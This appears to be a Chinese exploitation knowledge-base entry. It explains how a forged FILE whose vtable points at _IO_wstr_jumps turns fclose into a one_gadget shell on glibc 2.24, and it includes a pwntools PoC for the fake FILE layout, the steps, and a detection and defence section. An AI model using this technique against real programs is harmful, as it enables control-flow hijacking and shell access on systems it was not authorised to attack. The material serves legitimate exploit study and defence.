---
id: binary-pwn-heap-io-wstr-jumps-fclose-finish-wstr-finish-fp-e8-onegadget
title: glibc 2.24 vtable 校验绕过（_IO_wstr_jumps）：vtable 指向段内 _IO_wstr_jumps 使 fclose→__finish 调 _IO_wstr_finish，_wide_data+0x30 非零且 _flags2&8==0 时经 fp+0xe8 的指针调用 one_gadget
type: scenario
domain: binary
path: binary/pwn/heap
technique: vtable-check-io-wstr-jumps-fclose-wstr-finish-fp-e8-onegadget
tags:
- binary
- pwn
- heap
- glibc
- fsop
- vtable-check
- io-wstr-jumps
- io-wstr-finish
- fclose
- one-gadget
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-21'
updated: '2026-12-21'
verification:
  verified_by: verifier-V1483
  verified_at: '2026-12-21T17:48:09+08:00'
  notes: 已对照原文与图12-14核对：_IO_wstr_jumps 在段内(0x3c0<0xd68)，fclose→__finish 调 _IO_wstr_finish，[fp+0xa0]+0x30 非零且 fp+0x74(_flags2)&8==0 时 call [fp+0xe8] 到 one_gadget；PoC 偏移(0xa0/0xd8/0xe8)与原文一致；dedup 复核：与既有 _IO_wstrn_jumps+0x10-0x18/_IO_OVERFLOW/_IO_list_all 假 smallbin 卡共享 sink 但表/触发/布局不同，--force 理由成立；原文未声明受影响版本区间，affected_versions 已清除；未在本机复现。
url: /docs/binary/pwn/heap/binary-pwn-heap-io-wstr-jumps-fclose-finish-wstr-finish-fp-e8-onegadget/
draft: false
kb_aliases:
- glibc 2.24 vtable 校验绕过 _IO_wstr_jumps
- _IO_wstr_jumps fclose
- _IO_wstr_finish fp+0xe8
- fclose __finish _IO_wstr_finish one_gadget
- fp+0xa0 _wide_data +0x30 非零
- IO_validate_vtable 绕过 wstr_finish
---

## 一句话结论

`_IO_wstr_jumps` 同样位于 `__libc_IO_vtables` 段内（gdb：`_IO_wstr_jumps - __start___libc_IO_vtables = 0x3c0`，段长 0xd68，校验通过），其 `__finish` 槽（+0x10）为 `_IO_wstr_finish`；把伪造 FILE 的 vtable 直接设为 `_IO_wstr_jumps` 并对其调用 `fclose`，`_IO_FINISH(fp)` 就会进入 `_IO_wstr_finish(fp, 0)`：它取 `v3 = fp->_wide_data->_IO_buf_base`（即 `[fp+0xa0]` 所指对象 +0x30 处的值），当 `v3 != 0` 且 `(fp->_flags2 & 8) == 0` 时执行 `call qword ptr [fp+0xE8]`（实参 `rdi = v3`）；只需 `fp+0xa0` 指向一个 +0x30 处非零的地址、`fp+0x74`（_flags2）清零、`fp+0xe8` 放 one_gadget，即可在 fclose 时劫持 RIP 拿 shell。

## 原理

- **目标表在段内**：`IO_validate_vtable` 只校验 vtable 指针是否落在 `__start___libc_IO_vtables`..`__stop___libc_IO_vtables`；`_IO_wstr_jumps` 距段首 0x3c0（段长 0xd68），是合法指针，无需任何偏移错位。
- **`_IO_wstr_jumps` 的 __finish 槽**：该表的槽位排布与其它 `_IO_jump_t` 相同，`+0x10` 为 `__finish` = `_IO_wstr_finish`（原文 gdb：`__finish = ... <_IO_wstr_finish>`，`__overflow = <_IO_wstr_overflow>` 等）。
- **fclose → __finish**：`fclose` 在释放锁后执行 `_IO_FINISH(fp)`（`JUMP1(__finish, FP, 0)`），即 `fp->vtable->__finish(fp)`；因此 vtable=`_IO_wstr_jumps` 时直接进入 `_IO_wstr_finish(fp, dummy)`。
- **`_IO_wstr_finish` 源码/汇编**（glibc 2.24）：
  ```
  v2 = fp;
  v3 = fp->_wide_data->_IO_buf_base;
  if ( v3 && !(v2->_flags2 & 8) )
      (v2[1]._IO_read_end)(v3, &dummy);
  v2->_wide_data->_IO_buf_base = 0LL;
  _GI__IO_wdefault_finish(v2, 0);
  ```
  汇编关键序列：`mov rax, [rdi+0A0h]`（fp->_wide_data）→ `mov rdi, [rax+30h]`（_wide_data->_IO_buf_base → 第一实参 rdi）→ `test rdi, rdi; jz` → `test byte ptr [fp+74h], 8; jnz`（_flags2 & 8）→ `call qword ptr [fp+0E8h]`。`v2[1]._IO_read_end` 位于 `fp + sizeof(_IO_FILE)(0xd8) + 0x10 = fp + 0xe8`，正好复用 `_IO_FILE_plus` vtable 指针之后的槽位。
- **只控三个字段**：`fp+0xa0`（_wide_data）放任意指针 ptr，使 `[ptr+0x30] != 0`（原文用一个 .bss 地址 0x601030，其 +0x30 处值非零）；`fp+0x74`（_flags2）为 0；`fp+0xe8` 放 one_gadget。`rdi` 会被设为 `[ptr+0x30]` 的值，选不依赖参数约束的 one_gadget 即可。
- 与 `_IO_wstr_finish` 的同类到点（[fp+0xe8] 间接调用）一致：归到底都是「找一个段内跳表的槽位（__finish 或错位的 __overflow）把控制流带到 `_IO_wstr_finish`」，只是本方法用 fclose 的 __finish 槽、不需要 `_IO_list_all`/unsorted/smallbin 等堆侧布局。

## 触发条件

- glibc 2.24（存在 vtable 校验，且 `_IO_wstr_jumps.__finish` 仍为 `_IO_wstr_finish` 并保留 `(v2[1]._IO_read_end)(v3, &dummy)` 间接调用）。
- 可伪造 `_IO_FILE` 结构体并让程序对其调用 `fclose`（原文测试程序即 read 进全局 fake_file 后 `fclose(fp)`）。
- 已泄露 libc 基址，可计算 `_IO_wstr_jumps`（非导出符号，需离线定位）与 one_gadget；`_lock`（fp+0x88）要指向可加锁的零值区域。
- 存在一个已知地址 ptr 使 `[ptr+0x30] != 0`（.bss/.data 数据指针或 libc 内地址均可）。

## 利用步骤

1. 泄露 libc 地址。
2. 构造 fake FILE（沿用方法一模板即可）：`_flags=0`；`+0x74`（_flags2）=0；`+0x88`（_lock）= 指向零值处的指针；`+0xa0`（_wide_data）= 某个 `+0x30` 处值非零的地址；`+0xd8`（vtable）= `_IO_wstr_jumps`；`+0xe8` = one_gadget。
3. 触发 `fclose(fp)`：`_IO_acquire_lock` → `_IO_FINISH(fp)` → `vtable->__finish` = `_IO_wstr_finish` → 取 `[wide_data+0x30]` 非零且 `flags2 & 8 == 0` → `call [fp+0xe8]` → one_gadget → shell。
4. 原文在 gdb 中验证了 `_IO_wstr_jumps` 的段内位置（0x3c0 < 0xd68）与槽位 `__finish = _IO_wstr_finish`；其余字段布局与断点核对方式同方法一。

## PoC

```python
# 原文 fake_file 布局（glibc 2.24 64 位；sh = /bin/sh 地址，沿用方法一模板）
fake_file  = p64(0x0)                  # _flags
fake_file += p64(0x0)                  # _IO_read_ptr
fake_file += p64(0x0)                  # _IO_read_end
fake_file += p64(0x0)                  # _IO_read_base
fake_file += p64(0x0)                  # _IO_write_base
fake_file += p64(sh)                   # _IO_write_ptr（方法二实际不需要）
fake_file += p64(0x0)                  # _IO_write_end
fake_file += p64(0x0)                  # _IO_buf_base
fake_file += p64((sh - 100) // 2)      # _IO_buf_end（方法二实际不需要）
fake_file += b"\x00" * (0x88 - len(fake_file))  # padding to _lock
fake_file += p64(0x00601273)           # _lock -> qword 0
fake_file += b"\x00" * (0xa0 - len(fake_file))
fake_file += p64(0x601030)             # _wide_data: [ptr+0x30] != 0
fake_file += b"\x00" * (0xd8 - len(fake_file))  # padding to vtable
fake_file += p64(_IO_wstr_jumps)       # vtable: __finish 槽 = _IO_wstr_finish
fake_file += b"\x00" * (0xe8 - len(fake_file))
fake_file += p64(one_shot)             # fp+0xe8  ((fp[1])._IO_read_end) = one_gadget
```

```text
# 触发链
fclose(fp) -> _IO_FINISH(fp) == fp->vtable->__finish(fp)
           -> _IO_wstr_finish(fp, 0)
           -> if ([fp+0xa0]->[+0x30] != 0 && (*(u8*)(fp+0x74) & 8) == 0)
                  call qword ptr [fp+0xE8]
           -> one_gadget (rdi = [wide_data+0x30])
```

## 变体与关联

- 同篇方法一：[[binary-pwn-heap-io-str-jumps-plus8-fclose-finish-str-overflow-allocate-buffer-system]]（vtable=`_IO_str_jumps+0x8`，fclose → `__IO_str_overflow` → `[fp+0xe0](2*size+100)`）。
- 关联（同一到点 `_IO_wstr_finish → [fp+0xe8]`，但走 exit flush）：[[binary-pwn-heap-fsop-wstrn-jumps-wstr-finish-fake-smallbin]]（`_IO_wstrn_jumps+0x10-0x18`、`_IO_OVERFLOW`、`_IO_list_all`+smallbin[4]、`_wide_data=fp`、`_IO_buf_base=/bin/sh`）。
- 关联：[[binary-pwn-heap-fsop-io-wstr-jumps-double-chain-index]]（`_IO_wstr_jumps-8` 落到 `_IO_str_finish`、`_chain->_chain` 两级索引）；[[binary-pwn-heap-io-str-jumps-finish-free-buffer-system]]；[[binary-pwn-heap-glibc229-writable-vtable-fclose-finish-setcontext]]（2.29 段可写后覆写 `_IO_helper_jumps.__finish` 的 fclose 路线）。
- 变体：`_wide_data` 不必指向 fp 自身，任何 `+0x30` 为非零值的地址均可；`fp+0xe8` 可放 one_gadget 或（若可调参）任意函数指针。
- 边界：核心前提是程序会对伪造 FILE 调用 `fclose`（或触发 `_IO_FINISH`）；`_lock` 不可加锁会先崩；`_flags2 & 8` 置位或 `[wide_data+0x30]==0` 则不触发调用；更高版本若 `_IO_wstr_finish` 去掉该间接调用则失效（需按目标 libc 核对）。

## 检测与防御

- 检测：崩溃回溯出现 `fclose → _IO_wstr_finish`；伪造 FILE 的 vtable 为 `_IO_wstr_jumps` 且 `fp+0xe8` 为 one_gadget/任意函数地址、`_wide_data` 指向可疑地址；`_flags2 & 8 == 0` 且 `fp->_wide_data->_IO_buf_base` 异常。
- 防御：升级 glibc 并跟进 vtable 校验/`_IO_wstr_finish` 收紧；消除能伪造 FILE 结构体与 fclose 参数的堆漏洞；full RELRO + PIE；监控 fclose 路径异常调用栈与 `_IO_wstr_finish` 的异常调用来源。
